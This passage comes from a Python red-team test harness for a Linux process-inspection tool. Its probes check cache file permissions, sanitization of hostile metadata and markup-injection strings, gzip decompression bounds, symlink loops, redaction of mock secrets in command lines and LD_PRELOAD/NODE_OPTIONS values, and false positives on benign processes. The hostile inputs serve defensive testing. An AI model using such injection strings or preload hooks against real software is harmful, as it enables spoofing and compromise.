        perm_cache = tdir / "world.sqlite"
        perm_cache.write_bytes(b"")
        os.chmod(perm_cache, 0o644)
        conn_p = vocab._open_cache_nofollow(perm_cache)
        if conn_p is not None:
            conn_p.close()
        final_mode = oct(stat.S_IMODE(perm_cache.stat().st_mode))
        _record(
            results, probe_hashes, "RT_DOS_03_CACHE_PERM_0600", "dos_cache", {"initial_mode": "0o644"},
            final_mode == "0o600",
            {"final_mode": final_mode},
            "World-readable pre-existing cache file must be tightened to 0o600",
            "",
        )

        # RT_DOS_04: Malformed metadata sanitization (Pango + BiDi + ALM + CRLF + LS + NEL + C1 CSI)
        hostile_meta = "App\r\n<span color='green'>OK</span>\u202e\u061c\u2028\u0085\x9b31mEND"
        san = rules.sanitize_single_line(hostile_meta, escape_pango_xml=True, max_len=256)
        has_bad = any(ch in san for ch in ("\n", "\r", "\u202e", "\u061c", "\u2028", "\u0085", "\x9b", "<span"))
        _record(
            results, probe_hashes, "RT_DOS_04_MALFORMED_METADATA_SANITIZE", "dos_cache", hostile_meta,
            not has_bad,
            {"sanitized": san, "has_raw_alm_u061c": "\u061c" in san},
            "Hostile metadata must strip line breaks, Pango tags, BiDi (incl. U+061C ALM), and C1 CSI",
            "RC-13",
        )

        # RT_DOS_05: Malformed/high-ratio gzipped manpage source audit (no full decompress before slice)
        src_vocab = inspect.getsource(vocab._parse_manpage_index)
        uses_full_decomp = "gzip.decompress(raw)[:8192]" in src_vocab
        uses_read_bytes_before_size = "raw = f.read_bytes()\n" in src_vocab and "if len(raw) >" in src_vocab
        # Also test that a small corrupt .gz doesn't crash gzip module handling
        buf = io.BytesIO()
        with gzip.GzipFile(fileobj=buf, mode="wb") as gz:
            gz.write(b"A" * (1024 * 1024))  # benign 1 MiB zeros/As (~1 KiB compressed)
        bomb_bytes = buf.getvalue()
        full_len = len(gzip.decompress(bomb_bytes))
        _record(
            results, probe_hashes, "RT_DOS_05_MANPAGE_GZIP_FULL_DECOMP", "dos_cache", {"compressed_bytes": len(bomb_bytes), "expanded_bytes": full_len},
            (not uses_full_decomp) and (not uses_read_bytes_before_size),
            {"compressed_bytes": len(bomb_bytes), "expanded_bytes": full_len, "uses_full_decompress_before_slice": uses_full_decomp, "uses_unbounded_read_bytes": uses_read_bytes_before_size},
            "_parse_manpage_index must bound read and stream-decompress <= 8192 bytes instead of gzip.decompress(raw)[:8192]",
            "RC-14",
        )

        # RT_DOS_06: Huge cmdline (>128 KiB) bounded read & redact
        huge_path = tdir / "huge_cmdline"
        huge_blob = (b"app\x00" + b"--flag=" + b"A" * 160000 + b"\x00--token=SECRET_RT_HUGE\x00")
        huge_path.write_bytes(huge_blob)
        t0 = time.perf_counter()
        bounded = proc_inspect._read_bounded(huge_path, proc_inspect.MAX_CMDLINE_BYTES)
        argv_h = [p.decode("utf-8", errors="replace") for p in bounded.split(b"\x00") if p]
        red_h = rules.redact_cmdline(argv_h)
        ms = (time.perf_counter() - t0) * 1000.0
        _record(
            results, probe_hashes, "RT_DOS_06_HUGE_CMDLINE_BOUNDED", "dos_cache", {"blob_bytes": len(huge_blob)},
            (len(bounded) <= proc_inspect.MAX_CMDLINE_BYTES and all(len(x) <= 240 for x in red_h)),
            {"read_bytes": len(bounded), "redacted_max_arg_len": max(len(x) for x in red_h), "elapsed_ms": round(ms, 2)},
            "256 KiB synthetic cmdline must be capped at MAX_CMDLINE_BYTES and <=240 chars per arg",
            "",
        )

        # RT_DOS_07: Symlink loop directory inside _scan_fd_dir
        fd_loop_dir = tdir / "fd_loop"
        fd_loop_dir.mkdir()
        (fd_loop_dir / "0").symlink_to(fd_loop_dir / "1")
        (fd_loop_dir / "1").symlink_to(fd_loop_dir / "0")
        (fd_loop_dir / "2").symlink_to("anon_inode:[io_uring]")
        t0 = time.perf_counter()
        _b, _s, _p, iour = proc_inspect._scan_fd_dir(fd_loop_dir)
        loop_ms = (time.perf_counter() - t0) * 1000.0
        _record(
            results, probe_hashes, "RT_DOS_07_SYMLINK_LOOP_FD_DIR", "dos_cache", {"loop_entries": 3},
            (iour == 1 and loop_ms < 500.0),
            {"io_uring_fds": iour, "elapsed_ms": round(loop_ms, 2)},
            "_scan_fd_dir must not recurse/hang on symlink loops and must detect io_uring",
            "",
        )

    # ------------------------------------------------------------------
    # 4. SECRET LEAKAGE TRAPS (8 probes)
    # ------------------------------------------------------------------
    secret_argv_cases = [
        ("RT_SEC_01_API_KEY_UNDERSCORE", ["cli", "--api_key=MOCK_RT_APIKEY_1111"], ["MOCK_RT_APIKEY_1111"], ""),
        ("RT_SEC_02_SHORT_P_ATTACHED", ["mysql", "-u", "app", "-pMOCK_RT_MYSQLPW_2222"], ["MOCK_RT_MYSQLPW_2222"], "RC-15"),
        ("RT_SEC_03_AUTH_TOKEN_HEADER", ["curl", "-H", "Authorization: Token MOCK_RT_AUTHTOK_3333", "https://api.example/v2"], ["MOCK_RT_AUTHTOK_3333"], "RC-15"),
        ("RT_SEC_04_ENVSTYLE_ARGV_SECRETS", ["env", "AWS_ACCESS_KEY_ID=MOCK_RT_AWSID_4444", "GH_TOKEN=MOCK_RT_GHTOK_5555", "PRIVATE_KEY=MOCK_RT_PRIV_6666"], ["MOCK_RT_AWSID_4444", "MOCK_RT_GHTOK_5555", "MOCK_RT_PRIV_6666"], "RC-15"),
        ("RT_SEC_05_JSON_SECRET_ARGV", ["curl", "-d", '{"api_key":"MOCK_RT_JSONKEY_7777","password":"MOCK_RT_JSONPW_8888"}', "https://api.example/login"], ["MOCK_RT_JSONKEY_7777", "MOCK_RT_JSONPW_8888"], "RC-15"),
        ("RT_SEC_06_PEM_NO_END_MARKER", ["tool", "--key", "-----BEGIN EC PRIVATE KEY-----\nMOCK_RT_PEM_NOEND_9999"], ["MOCK_RT_PEM_NOEND_9999"], ""),
        ("RT_SEC_07_PREFIXED_FLAG_AND_BASIC", ["cli", "--db-password=MOCK_RT_DBPW_1212", "-H", "Authorization: Basic dXNlcjpNT0NLUlcxMzEz"], ["MOCK_RT_DBPW_1212", "dXNlcjpNT0NLUlcxMzEz"], "RC-15"),
    ]
    for pid, argv_s, markers, rc in secret_argv_cases:
        red = " ".join(rules.redact_cmdline(argv_s))
        leaked = [m for m in markers if m in red]
        _record(
            results, probe_hashes, pid, "secret_leakage", argv_s,
            len(leaked) == 0,
            {"leaked_markers": leaked, "redacted": red},
            "All mock secret markers must be redacted from cmdline",
            rc,
        )

    # RT_SEC_08: Secrets inside NODE_OPTIONS / LD_PRELOAD via summarize_environ_keys
    env_tricky = {
        "NODE_OPTIONS": "--require /opt/app/init.js --api-key=MOCK_RT_NODE_SEC_4141",
        "LD_PRELOAD": "/tmp/hook.so?token=MOCK_RT_LD_SEC_5252",
    }
    esum = rules.summarize_environ_keys(env_tricky)
    esum_s = json.dumps(esum)
    leaked_env = [m for m in ("MOCK_RT_NODE_SEC_4141", "MOCK_RT_LD_SEC_5252") if m in esum_s]
    _record(
        results, probe_hashes, "RT_SEC_08_ENV_HOOK_TARGET_SECRET", "secret_leakage", env_tricky,
        len(leaked_env) == 0,
        {"leaked_markers": leaked_env, "hook_targets": esum.get("hook_targets")},
        "summarize_environ_keys must redact secret values embedded inside NODE_OPTIONS/LD_PRELOAD",
        "RC-15",
    )

    # ------------------------------------------------------------------
    # 5. MINIMAL-PAIR BENIGN TWINS (6 probes)
    # ------------------------------------------------------------------
    twin_cases = [
        ("RT_TWIN_01_SYSTEMCTL", {"comm": "systemctl", "exe": "/usr/bin/systemctl", "kthread_flag": 0, "package": "systemd", "argv": ["systemctl", "status", "cron"]}),
        ("RT_TWIN_02_LS", {"comm": "ls", "exe": "/usr/bin/ls", "kthread_flag": 0, "package": "coreutils", "argv": ["ls", "-la", "/tmp"]}),
        ("RT_TWIN_03_BENIGN_PRCTL_TOKIO", {"comm": "tokio-rt-worker", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "-c", "import ctypes; ctypes.CDLL(None).prctl(15, b'tokio-rt-worker', 0, 0, 0)"]}),
        ("RT_TWIN_04_JOURNALD_IO_URING", {"comm": "systemd-journal", "exe": "/usr/lib/systemd/systemd-journald", "kthread_flag": 0, "package": "systemd", "io_uring_fds": 2}),
        ("RT_TWIN_05_BENIGN_SSH", {"comm": "ssh", "exe": "/usr/bin/ssh", "kthread_flag": 0, "package": "openssh-client", "open_buckets": {"Sensitive": ["/home/tester/.ssh/config"]}, "net_outbound": ["192.0.2.10:22"]}),
        ("RT_TWIN_06_PKG_RSYNC_T3", {"comm": "rsync", "exe": "/usr/bin/rsync", "kthread_flag": 0, "package": "rsync", "static_tier": "T3", "static_code": "rt.heuristic.coincidence"}),
    ]
    for pid, item in twin_cases:
        codes, lvl, score, _expl = _eval_proc(oracle, item)
        _record(
            results, probe_hashes, pid, "benign_twins", item,
            lvl not in ("HIGH", "CRITICAL"),
            {"codes": codes, "level": lvl, "score": score},
            "Benign twin must NOT trigger HIGH or CRITICAL verdict",
            "",
        )

    # ------------------------------------------------------------------
    # 6. UI PANGO MARKUP & SANITIZER SAFETY (4 probes)
    # ------------------------------------------------------------------
    # RT_UI_01: Entity truncation split bug
    ent_in = "<span a='x'>hi</span>"
    ent_out = rules.sanitize_single_line(ent_in, escape_pango_xml=True, max_len=12)
    broken_entity = bool(re.search(r"&(?:[a-z]{1,4}|#\d{1,3})…$", ent_out))
    _record(
        results, probe_hashes, "RT_UI_01_ENTITY_TRUNCATION_SPLIT", "ui_pango_safety", {"text": ent_in, "max_len": 12},
        not broken_entity,
        {"rendered": ent_out, "broken_xml_entity": broken_entity},
        "sanitize_single_line truncation must not split XML entities into invalid Pango markup",
        "RC-16",
    )

    # RT_UI_02: BiDi Arabic Letter Mark U+061C
    alm_in = "safe\u061c.txt"
    alm_out = rules.sanitize_single_line(alm_in, escape_pango_xml=True, max_len=64)
    _record(
        results, probe_hashes, "RT_UI_02_BIDI_ALM_U061C", "ui_pango_safety", alm_in,
        "\u061c" not in alm_out,
        {"rendered": repr(alm_out)},
        "sanitize_single_line must strip Arabic Letter Mark U+061C",
        "RC-13",
    )

    # RT_UI_03: Risk markup escaping check
    hostile_lvl = "INFO'><b>FAKE</b><span color='green"
    # Replicate desktop_processes._risk_markup logic
    safe_lvl = rules.sanitize_single_line(hostile_lvl, escape_pango_xml=True, max_len=16)
    markup = f"<span foreground='#94a3b8'><b>{safe_lvl}</b></span>"
    # Check inner content has no raw < or > or unescaped '
    inner = markup[len("<span foreground='#94a3b8'><b>"):-len("</b></span>")]
    pango_clean = not any(ch in inner for ch in ("<", ">", "'"))
    _record(
        results, probe_hashes, "RT_UI_03_RISK_MARKUP_ESCAPING", "ui_pango_safety", hostile_lvl,
        pango_clean,
        {"markup": markup, "inner": inner},
        "Pango markup column must escape <, >, and ' inside risk level",
        "RC-16" if not pango_clean else "",
    )

    # RT_UI_04: Static AST audit of desktop_processes.py for unsanitized interpolations
    dp_src = DESKTOP_UI_PATH.read_text(encoding="utf-8")
    tree = ast.parse(dp_src)
    markup_cols: list[str] = []
    raw_field_lines: list[tuple[int, str]] = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            for kw in node.keywords:
                if kw.arg == "markup":
                    markup_cols.append(f"L{node.lineno}")
    for lineno, line in enumerate(dp_src.splitlines(), 1):
        if any(tok in line for tok in ("sp.cwd", "node.mem_mode", "Package: {pkg", "Findings: {codes}", "expl.epistemic_tier if")):
            if "sanitize_single_line" not in line:
                raw_field_lines.append((lineno, line.strip()))
    _record(
        results, probe_hashes, "RT_UI_04_DESKTOP_UI_STATIC_AUDIT", "ui_pango_safety", {"file": "desktop_processes.py", "markup_cols": markup_cols},
        len(raw_field_lines) == 0,
        {"markup_col_sites": markup_cols, "unsanitized_text_sites": raw_field_lines},
        "All fields interpolated into Gtk.TreeStore / Label should be re-sanitized defensively at UI boundary",
        "RC-16",
    )

    # Disjointness check against dev corpus
    overlap = set(probe_hashes) & dev_hashes
    passed = sum(1 for r in results if r["passed"])
    failed = sum(1 for r in results if not r["passed"])

    # Group failures by rc_hint
    rc_summary: dict[str, list[str]] = {}
    for r in results:
        if not r["passed"]:
            key = r["rc_hint"] or "UNGROUPED"
            rc_summary.setdefault(key, []).append(r["id"])

    return {
        "schema": "hearthproc-redteam-round1-v1",
        "probe_count": len(results),
        "passed": passed,
        "failed": failed,
        "pass_rate_pct": round(100.0 * passed / max(1, len(results)), 2),
        "dev_corpus_sha256": corpus.get("corpus_sha256", ""),
        "dev_corpus_hash_count": len(dev_hashes),
        "redteam_unique_hash_count": len(set(probe_hashes)),
        "sha256_overlap_count": len(overlap),
        "sha256_overlap_hashes": sorted(overlap),
        "failures_by_rc": rc_summary,
        "results": results,
    }


def main() -> int:
    report = run_wargame()
    out_path = Path(__file__).resolve().parent / "round1_report.json"
    out_dir = Path("/out")
    txt = json.dumps(report, indent=2, sort_keys=False)
    if out_dir.is_dir() and os.access(out_dir, os.W_OK):
        (out_dir / "round1_report.json").write_text(txt, encoding="utf-8")
    else:
        out_path.write_text(txt, encoding="utf-8")
    print(json.dumps({
        "probe_count": report["probe_count"],
        "passed": report["passed"],
        "failed": report["failed"],
        "pass_rate_pct": report["pass_rate_pct"],
        "sha256_overlap_count": report["sha256_overlap_count"],
        "failures_by_rc": report["failures_by_rc"],
    }, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
